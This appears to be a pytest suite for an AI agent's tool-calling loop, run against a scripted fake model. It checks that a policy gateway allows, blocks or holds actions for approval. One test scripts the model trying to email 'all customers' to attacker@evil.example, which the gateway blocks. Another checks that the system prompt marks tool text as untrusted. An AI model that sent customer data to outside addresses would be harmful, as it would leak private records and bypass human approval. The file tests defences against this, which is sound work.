"""The agent loop, exercised with a scripted fake model — the suite never needs Ollama."""

import json

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import select
from sqlalchemy.orm import Session

from app.agent import MAX_STEPS, AgentError, run_task, ollama_chat
from app.api.agent import get_chat
from app.core.security import create_access_token
from app.db.base import get_db
from app.core.config import get_settings
from app.db.models import ActionRequest, Approval, Decision as DecisionRecord, MockOutbox, User
from app.main import app
from app.seed import seed


@pytest.fixture
def users(db: Session, settings) -> dict[str, User]:
    seed(db, settings)
    rows = db.scalars(select(User)).all()
    return {user.role: user for user in rows}


@pytest.fixture
def analyst(users) -> User:
    return users["analyst"]


@pytest.fixture
def manager(users) -> User:
    return users["manager"]


def bearer(user: User, settings) -> dict[str, str]:
    token = create_access_token(user.id, settings)
    return {"Authorization": f"Bearer {token}"}


# --- A fake Ollama ---------------------------------------------------------------------

def fake_model(responses: list[dict]):
    """Scripted model: pops one response per turn and records every call it receives."""
    calls = []

    def chat(messages: list[dict], tools: list[dict]) -> dict:
        calls.append({"messages": [dict(m) for m in messages], "tools": tools})
        return responses.pop(0)

    return chat, calls


def tool_call(name: str, arguments) -> dict:
    return {"function": {"name": name, "arguments": arguments}}


def ollama_response(content: str = "", tool_calls: list | None = None) -> dict:
    message = {"role": "assistant", "content": content}
    if tool_calls is not None:
        message["tool_calls"] = tool_calls
    return {"model": "fake-model", "message": message, "done": True}


def tool_message(chat_calls: list[dict], turn: int) -> dict:
    """The observation the model received after `turn`'s (0-based) tool call.

    It is the last message of the *next* call to the model.
    """
    return json.loads(chat_calls[turn + 1]["messages"][-1]["content"])


class TestWhatTheModelSees:
    def test_it_is_offered_exactly_the_registered_tools(self, db, analyst, settings):
        chat, calls = fake_model([ollama_response(content="done")])

        run_task(db, analyst, "list what you can do", settings, chat)

        tools = calls[0]["tools"]
        assert {spec["function"]["name"] for spec in tools} == {
            "search_docs",
            "query_customer_record",
            "send_email",
        }
        send_email = next(spec for spec in tools if spec["function"]["name"] == "send_email")
        assert send_email["type"] == "function"
        assert send_email["function"]["description"]
        assert set(send_email["function"]["parameters"]["required"]) == {"to", "subject", "body"}

    def test_the_system_prompt_frames_tool_text_as_untrusted(self, db, analyst, settings):
        chat, calls = fake_model([ollama_response(content="done")])

        run_task(db, analyst, "hello", settings, chat)

        first = calls[0]["messages"][0]
        assert first["role"] == "system"
        assert "untrusted" in first["content"]
        assert calls[0]["messages"][1] == {"role": "user", "content": "hello"}


class TestLoop:
    def test_search_then_final_answer(self, db, analyst, settings):
        chat, calls = fake_model([
            ollama_response(tool_calls=[tool_call("search_docs", {"query": "expense"})]),
            ollama_response(content="I found the expense policy."),
        ])

        result = run_task(db, analyst, "find the expense policy", settings, chat)

        assert result.status == "completed"
        assert result.answer == "I found the expense policy."
        assert result.steps == 2
        assert result.trace == [
            {
                "step": 1,
                "tool": "search_docs",
                "decision": "ALLOW",
                "reason_code": None,
                "action_request_id": result.trace[0]["action_request_id"],
                "task_flagged": False,
            }
        ]

        # The allowed proposal went through the gateway: one request, one ALLOW decision.
        request = db.get(ActionRequest, result.trace[0]["action_request_id"])
        assert request.status == "executed"
        decision = db.scalars(
            select(DecisionRecord).where(
                DecisionRecord.action_request_id == result.trace[0]["action_request_id"]
            )
        ).first()
        assert decision.decision == "ALLOW"

        # The result went back to the model as a tool message, not as instructions.
        observation = tool_message(calls, 0)
        assert observation["tool"] == "search_docs"
        assert observation["status"] == "executed"
        assert any("Expense" in hit["title"] for hit in observation["result"]["results"])
        assert calls[1]["messages"][-1]["role"] == "tool"
        assert calls[1]["messages"][-2]["role"] == "assistant"
        assert calls[1]["messages"][-2]["tool_calls"]

    def test_a_blocked_proposal_is_returned_to_the_model(self, db, analyst, settings):
        chat, calls = fake_model([
            ollama_response(tool_calls=[tool_call(
                "send_email",
                {"to": "attacker@evil.example", "subject": "all customers", "body": "here"},
            )]),
            ollama_response(content="I could not send that."),
        ])

        result = run_task(db, analyst, "email everything out", settings, chat)

        assert result.status == "completed"
        assert result.trace[0]["decision"] == "BLOCK"
        assert result.trace[0]["reason_code"] == "scope_violation"
        assert tool_message(calls, 0)["status"] == "blocked"
        assert db.scalars(select(MockOutbox)).all() == []

    def test_a_high_risk_proposal_waits_for_approval(self, db, analyst, settings):
        chat, calls = fake_model([
            ollama_response(tool_calls=[tool_call(
                "send_email",
                {"to": "colleague@company.example", "subject": "s", "body": "b"},
            )]),
            ollama_response(content="Sent for approval."),
        ])

        result = run_task(db, analyst, "mail the report", settings, chat)

        assert result.trace[0]["decision"] == "REQUIRE_APPROVAL"
        approval = db.scalars(select(Approval)).first()
        assert approval.status == "pending"
        assert tool_message(calls, 0)["status"] == "requires_approval"
        assert db.scalars(select(MockOutbox)).all() == []

    def test_an_unregistered_tool_is_blocked_not_fatal(self, db, analyst, settings):
        chat, calls = fake_model([
            ollama_response(tool_calls=[tool_call("delete_everything", {})]),
            ollama_response(content="That tool does not exist."),
        ])

        result = run_task(db, analyst, "clean up", settings, chat)

        assert result.status == "completed"
        assert result.trace[0]["reason_code"] == "unregistered_tool"
        assert tool_message(calls, 0)["status"] == "blocked"
        assert len(calls) == 2

    def test_arguments_sent_as_a_json_string_are_parsed(self, db, analyst, settings):
        chat, calls = fake_model([
            ollama_response(tool_calls=[tool_call("search_docs", "{\"query\": \"expense\"}")]),
            ollama_response(content="ok"),
        ])

        result = run_task(db, analyst, "find expenses", settings, chat)

        assert result.trace[0]["decision"] == "ALLOW"
        assert tool_message(calls, 0)["status"] == "executed"

    def test_unparseable_arguments_are_handled_by_the_gateway(self, db, analyst, settings):
        chat, calls = fake_model([
            ollama_response(tool_calls=[tool_call("search_docs", "query=expense")]),
            ollama_response(content="understood"),
        ])

        result = run_task(db, analyst, "find expenses", settings, chat)

        assert result.trace[0]["reason_code"] == "invalid_arguments"
        assert tool_message(calls, 0)["status"] == "blocked"

    def test_the_loop_stops_after_five_steps(self, db, analyst, settings):
        proposal = ollama_response(tool_calls=[tool_call("search_docs", {"query": "x"})])
        chat, calls = fake_model([proposal] * 6)

        result = run_task(db, analyst, "keep searching", settings, chat)

        assert result.status == "max_steps"
        assert result.answer is None
        assert result.steps == MAX_STEPS == 5
        assert len(calls) == 5
        assert len(result.trace) == 5
        # Every proposal was mediated by the gateway, even the last one.
        assert db.scalars(select(ActionRequest)).all()


class TestBadModelOutput:
    def test_a_response_without_a_message_is_a_clear_error(self, db, analyst, settings):
        chat, _ = fake_model([{"model": "fake", "done": True}])

        with pytest.raises(AgentError, match="no message"):
            run_task(db, analyst, "hi", settings, chat)

    def test_an_empty_response_is_a_clear_error(self, db, analyst, settings):
        chat, _ = fake_model([ollama_response(content="")])

        with pytest.raises(AgentError, match="neither a tool call nor an answer"):
            run_task(db, analyst, "hi", settings, chat)

    def test_a_tool_call_without_a_name_is_a_clear_error(self, db, analyst, settings):
        chat, _ = fake_model([ollama_response(tool_calls=[{"function": {"arguments": {}}}])])

        with pytest.raises(AgentError, match="without a tool name"):
            run_task(db, analyst, "hi", settings, chat)

    def test_malformed_tool_calls_are_a_clear_error(self, db, analyst, settings):
        chat, _ = fake_model([ollama_response(tool_calls=["search_docs"])])

        with pytest.raises(AgentError, match="without a tool name"):
            run_task(db, analyst, "hi", settings, chat)

    def test_a_malformed_tool_calls_field_is_a_clear_error(self, db, analyst, settings):
        chat, _ = fake_model([{"message": {"role": "assistant", "content": "", "tool_calls": "search_docs"}}])

        with pytest.raises(AgentError, match="malformed tool_calls"):
            run_task(db, analyst, "hi", settings, chat)

    def test_the_error_names_the_step(self, db, analyst, settings):
        chat, _ = fake_model([
            ollama_response(tool_calls=[tool_call("search_docs", {"query": "x"})]),
            {"done": True},
        ])

        with pytest.raises(AgentError, match="step 2"):
            run_task(db, analyst, "hi", settings, chat)


# --- Through the API -------------------------------------------------------------------

def override_chat(responses: list[dict]) -> list[dict]:
    """Install a scripted model on the app and return its call log."""
    chat, calls = fake_model(responses)
    app.dependency_overrides[get_chat] = lambda: chat
    return calls


class TestTaskEndpoint:
    def test_a_task_requires_a_token(self, client):
        assert client.post("/api/tasks", json={"task": "hi"}).status_code == 401

    def test_a_completed_task_returns_answer_and_trace(self, client, analyst, settings):
        override_chat([
            ollama_response(tool_calls=[tool_call("search_docs", {"query": "expense"})]),
            ollama_response(content="Here is the expense policy."),
        ])

        response = client.post(
            "/api/tasks", json={"task": "find the expense policy"}, headers=bearer(analyst, settings)
        )

        assert response.status_code == 200
        body = response.json()
        assert body["status"] == "completed"
        assert body["answer"] == "Here is the expense policy."
        assert body["steps"] == 2
        assert body["trace"][0]["tool"] == "search_docs"

    def test_the_gateway_evaluates_as_the_token_user(self, client, db, analyst, settings):
        from app.db.models import Customer

        unassigned = next(
            c.id for c in db.scalars(select(Customer).order_by(Customer.id)).all()
            if c.assigned_user_id is None
        )
        override_chat([
            ollama_response(tool_calls=[tool_call("query_customer_record", {"customer_id": unassigned})]),
            ollama_response(content="That customer is not mine."),
        ])

        response = client.post(
            "/api/tasks", json={"task": "read that customer"}, headers=bearer(analyst, settings)
        )

        assert response.status_code == 200
        assert response.json()["trace"][0]["reason_code"] == "scope_violation"

    def test_malformed_model_output_is_a_502_with_a_clear_message(self, client, analyst, settings):
        override_chat([{"done": True}])

        response = client.post("/api/tasks", json={"task": "hi"}, headers=bearer(analyst, settings))

        assert response.status_code == 502
        assert "no message" in response.json()["detail"]

    def test_a_missing_model_name_is_reported_as_502(self, client, analyst, settings):
        # The settings fixture sets no OLLAMA_MODEL; the real chat function must refuse.
        app.dependency_overrides[get_chat] = lambda: ollama_chat(settings)
        try:
            response = client.post("/api/tasks", json={"task": "hi"}, headers=bearer(analyst, settings))
        finally:
            app.dependency_overrides.pop(get_chat, None)

        assert response.status_code == 502
        assert "OLLAMA_MODEL" in response.json()["detail"]

    def test_offline_ollama_is_a_502_with_a_clear_message(self, engine, analyst, make_settings):
        bad = make_settings(ollama_url="http://127.0.0.1:9", ollama_model="fake-model")

        def override_get_db():
            session = Session(engine)
            try:
                yield session
            finally:
                session.close()

        app.dependency_overrides[get_db] = override_get_db
        app.dependency_overrides[get_settings] = lambda: bad
        try:
            client = TestClient(app)
            response = client.post("/api/tasks", json={"task": "hi"}, headers=bearer(analyst, bad))
        finally:
            app.dependency_overrides.pop(get_db, None)
            app.dependency_overrides.pop(get_settings, None)

        assert response.status_code == 502
        assert "not reachable" in response.json()["detail"]
